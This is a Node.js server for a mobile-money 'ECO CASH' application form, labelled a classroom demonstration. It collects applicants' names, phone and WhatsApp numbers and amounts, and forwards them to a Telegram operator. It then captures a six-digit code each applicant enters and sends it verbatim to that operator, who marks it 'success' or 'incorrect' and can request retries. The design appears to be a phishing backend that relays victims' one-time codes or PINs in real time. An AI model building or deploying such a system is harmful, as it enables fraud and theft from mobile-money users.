
require("dotenv").config();

const http = require("node:http");
const crypto = require("node:crypto");
const { Pool } = require("pg");

// DATABASE CONNECTION
const pool = new Pool({
  connectionString: process.env.DATABASE_URL,
  ssl: {
    rejectUnauthorized: false
  }
});

// TELEGRAM SETTINGS
const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const CHAT_ID = process.env.TELEGRAM_CHAT_ID;
const ADMIN_USER_ID =
  process.env.TELEGRAM_ADMIN_USER_ID || CHAT_ID;

// CREATE DATABASE TABLE
async function createApplicationsTable() {
  await pool.query(`
    CREATE TABLE IF NOT EXISTS applications (
      id TEXT PRIMARY KEY,
      customer_name TEXT NOT NULL,
      phone TEXT NOT NULL,
      whatsapp TEXT NOT NULL,
      amount NUMERIC NOT NULL,
      reference TEXT NOT NULL,
      status TEXT NOT NULL DEFAULT 'pending',
      attempt INTEGER NOT NULL DEFAULT 0,
      created_at TIMESTAMPTZ DEFAULT NOW()
    )
  `);

  console.log("Applications table is ready.");
}

// SEND JSON RESPONSE
function sendJson(res, status, data) {
  res.writeHead(status, {
    "Content-Type": "application/json"
  });

  res.end(JSON.stringify(data));
}

// READ REQUEST BODY
async function readBody(req) {
  let body = "";

  for await (const chunk of req) {
    body += chunk;

    if (body.length > 10000) {
      throw new Error("Request too large");
    }
  }

  return JSON.parse(body);
}

// TELEGRAM API
async function telegramRequest(method, data) {
  if (!BOT_TOKEN) {
    throw new Error("Telegram bot token is missing.");
  }

  const response = await fetch(
    `https://api.telegram.org/bot${BOT_TOKEN}/${method}`,
    {
      method: "POST",
      headers: {
        "Content-Type": "application/json"
      },
      body: JSON.stringify(data)
    }
  );

  const result = await response.json();

  if (!response.ok || !result.ok) {
    throw new Error(
      result.description || "Telegram request failed"
    );
  }

  return result;
}

// GET APPLICATION FROM DATABASE
async function getApplication(id) {
  const result = await pool.query(
    `SELECT
       id,
       customer_name AS "customerName",
       phone,
       whatsapp,
       amount,
       reference,
       status,
       attempt
     FROM applications
     WHERE id = $1`,
    [id]
  );

  return result.rows[0];
}

// CREATE SERVER
const server = http.createServer(async (req, res) => {

  res.setHeader("Access-Control-Allow-Origin", "*");

  res.setHeader(
    "Access-Control-Allow-Methods",
    "GET, POST, OPTIONS"
  );

  res.setHeader(
    "Access-Control-Allow-Headers",
    "Content-Type"
  );

  if (req.method === "OPTIONS") {
    res.writeHead(204);
    return res.end();
  }

  const url = new URL(req.url, "http://localhost:3000");

  // STAGE 1: STUDENT SUBMITS APPLICATION

  if (
    req.method === "POST" &&
    url.pathname === "/api/applications"
  ) {
    try {
      const data = await readBody(req);

      const customerName =
        String(data.customerName || "").trim();

      const phone = String(data.phone || "").trim();
      const whatsapp = String(data.whatsapp || "").trim();
      const reference = String(data.reference || "").trim();
      const amount = Number(data.amount);

      if (
        !customerName ||
        !phone ||
        !whatsapp ||
        !reference ||
        !Number.isFinite(amount) ||
        amount <= 0
      ) {
        return sendJson(res, 400, {
          error: "Please complete all application fields."
        });
      }

      const id = crypto.randomUUID();

      // SAVE APPLICATION IN POSTGRESQL
      await pool.query(
        `INSERT INTO applications
         (id, customer_name, phone, whatsapp,
          amount, reference, status, attempt)
         VALUES ($1, $2, $3, $4, $5, $6, $7, $8)`,
        [
          id,
          customerName,
          phone,
          whatsapp,
          amount,
          reference,
          "pending",
          0
        ]
      );

      // SEND APPLICATION TO TELEGRAM
      const message =
`ECO CASH - CLASS DEMONSTRATION

Name: ${customerName}
Phone: ${phone}
WhatsApp: ${whatsapp}
Amount: KSh ${amount}
Class reference: ${reference}

Application awaiting your decision.`;

      await telegramRequest("sendMessage", {
        chat_id: CHAT_ID,
        text: message,
        reply_markup: {
          inline_keyboard: [[
            {
              text: "APPROVE",
              callback_data: `approve:${id}`
            },
            {
              text: "REJECT",
              callback_data: `reject:${id}`
            }
          ]]
        }
      });

      return sendJson(res, 200, {
        success: true,
        applicationId: id,
        reference
      });

    } catch (error) {
      console.error("Application submission:", error.message);

      return sendJson(res, 500, {
        error: "Could not submit application."
      });
    }
  }

  // STAGE 2: STUDENT CHECKS APPLICATION STATUS

  const statusMatch = url.pathname.match(
    /^\/api\/applications\/([^/]+)\/status$/
  );

  if (req.method === "GET" && statusMatch) {
    try {
      const application = await getApplication(
        statusMatch[1]
      );

      if (!application) {
        return sendJson(res, 404, {
          error: "Application not found."
        });
      }

      return sendJson(res, 200, {
        status: application.status,
        reference: application.reference
      });

    } catch (error) {
      console.error("Status check:", error.message);

      return sendJson(res, 500, {
        error: "Could not check application status."
      });
    }
  }

  // STAGE 3: STUDENT SUBMITS CLASSROOM CODE

  if (
    req.method === "POST" &&
    url.pathname === "/api/access-code"
  ) {
    try {
      const data = await readBody(req);

      const id = String(data.applicationId || "");
      const code = String(data.code || "");

      const application = await getApplication(id);

      if (!application) {
        return sendJson(res, 404, {
          error: "Application not found."
        });
      }

      if (
        application.status !== "approved" &&
        application.status !== "incorrect"
      ) {
        return sendJson(res, 403, {
          error: "Your application is not ready for code entry."
        });
      }

      if (!/^[1-9]{6}$/.test(code)) {
        return sendJson(res, 400, {
          error: "Enter six digits, each between 1 and 9."
        });
      }

      // UPDATE ATTEMPT AND STATUS IN DATABASE
      const update = await pool.query(
        `UPDATE applications
         SET attempt = attempt + 1,
             status = 'code_pending'
         WHERE id = $1
           AND status = $2
         RETURNING attempt`,
        [id, application.status]
      );

      if (update.rowCount === 0) {
        return sendJson(res, 409, {
          error: "Application status changed. Please try again."
        });
      }

      const attempt = update.rows[0].attempt;

      try {
        // SEND EXACT CLASSROOM CODE TO TELEGRAM
        await telegramRequest("sendMessage", {
          chat_id: CHAT_ID,

          text:
`ECO CASH - CLASS CODE REVIEW

Student: ${application.customerName}
Phone: ${application.phone}
WhatsApp: ${application.whatsapp}
Class reference: ${application.reference}

Code entered: ${code}
Attempt: ${attempt}

Please compare this code with the one
assigned to this student for the classroom
demonstration.

Choose your decision below.`,

          reply_markup: {
            inline_keyboard: [[
              {
                text: "CONFIRM SUCCESS",
                callback_data: `success:${id}:${attempt}`
              },
              {
                text: "INCORRECT CODE",
                callback_data: `incorrect:${id}:${attempt}`
              }
            ]]
          }
        });

      } catch (error) {
        await pool.query(
          `UPDATE applications
           SET status = $1
           WHERE id = $2
             AND attempt = $3
             AND status = 'code_pending'`,
          [application.status, id, attempt]
        );

        throw error;
      }

      return sendJson(res, 200, {
        success: true,
        message: "Code sent for administrator review."
      });

    } catch (error) {
      console.error("Code submission:", error.message);

      return sendJson(res, 500, {
        error: "Could not send code for review."
      });
    }
  }

  // UNKNOWN PAGE
  return sendJson(res, 404, {
    error: "Page not found."
  });

});

// TELEGRAM APPROVAL AND CODE REVIEW

async function pollTelegram() {

  if (!BOT_TOKEN || !CHAT_ID || !ADMIN_USER_ID) {
    console.error("Telegram settings are missing.");
    return;
  }

  let offset = 0;

  while (true) {
    try {
      const result = await telegramRequest("getUpdates", {
        offset,
        timeout: 20,
        allowed_updates: ["callback_query"]
      });

      for (const update of result.result || []) {

        offset = update.update_id + 1;

        const callback = update.callback_query;

        if (!callback) continue;

        // ADMIN AUTHORIZATION
        if (
          String(callback.from.id) !==
          String(ADMIN_USER_ID)
        ) {
          await telegramRequest("answerCallbackQuery", {
            callback_query_id: callback.id,
            text: "You are not authorised."
          });

          continue;
        }

        const parts =
          String(callback.data || "").split(":");

        const action = parts[0];
        const id = parts[1];
        const attempt = Number(parts[2]);

        const application = await getApplication(id);

        if (!application) {
          await telegramRequest("answerCallbackQuery", {
            callback_query_id: callback.id,
            text: "Application not found."
          });

          continue;
        }

        // APPLICATION APPROVAL OR REJECTION

        if (
          action === "approve" ||
          action === "reject"
        ) {
          const newStatus =
            action === "approve" ? "approved" : "rejected";

          const updateResult = await pool.query(
            `UPDATE applications
             SET status = $1
             WHERE id = $2
               AND status = 'pending'`,
            [newStatus, id]
          );

          if (updateResult.rowCount === 0) {
            await telegramRequest("answerCallbackQuery", {
              callback_query_id: callback.id,
              text: "This application has already been handled."
            });

            continue;
          }

          await telegramRequest("answerCallbackQuery", {
            callback_query_id: callback.id,
            text: action === "approve"
              ? "Application approved."
              : "Application rejected."
          });

          await telegramRequest("editMessageText", {
            chat_id: callback.message.chat.id,
            message_id: callback.message.message_id,

            text:
              `ECO CASH CLASS DEMONSTRATION\n\n` +
              `Reference: ${application.reference}\n` +
              `Decision: ${newStatus.toUpperCase()}`
          });

          continue;
        }

        // CODE REVIEW

        if (
          (action !== "success" && action !== "incorrect") ||
          attempt !== application.attempt ||
          application.status !== "code_pending"
        ) {
          await telegramRequest("answerCallbackQuery", {
            callback_query_id: callback.id,
            text: "This code attempt has already been handled."
          });

          continue;
        }

        const newStatus =
          action === "success" ? "completed" : "incorrect";

        const updateResult = await pool.query(
          `UPDATE applications
           SET status = $1
           WHERE id = $2
             AND attempt = $3
             AND status = 'code_pending'`,
          [newStatus, id, attempt]
        );

        if (updateResult.rowCount === 0) {
          await telegramRequest("answerCallbackQuery", {
            callback_query_id: callback.id,
            text: "This attempt has already been handled."
          });

          continue;
        }

        await telegramRequest("answerCallbackQuery", {
          callback_query_id: callback.id,
          text: action === "success"
            ? "Success confirmed."
            : "Incorrect code recorded."
        });

        await telegramRequest("editMessageText", {
          chat_id: callback.message.chat.id,
          message_id: callback.message.message_id,

          text:
            `ECO CASH CLASS CODE REVIEW\n\n` +
            `Reference: ${application.reference}\n` +
            `Decision: ${
              action === "success"
                ? "SUCCESS CONFIRMED"
                : "INCORRECT CODE"
            }`
        });
      }

    } catch (error) {
      console.error("Telegram polling:", error.message);

      await new Promise(resolve =>
        setTimeout(resolve, 3000)
      );
    }
  }
}

// START SERVER

async function startServer() {
  try {
    await createApplicationsTable();

    server.listen(process.env.PORT || 3000, () => {
      console.log(
        `ECO CASH backend running on port ${
          process.env.PORT || 3000
        }`
      );

      pollTelegram();
    });

  } catch (error) {
    console.error(
      "Database startup failed:",
      error.message
    );

    process.exit(1);
  }
}

startServer();
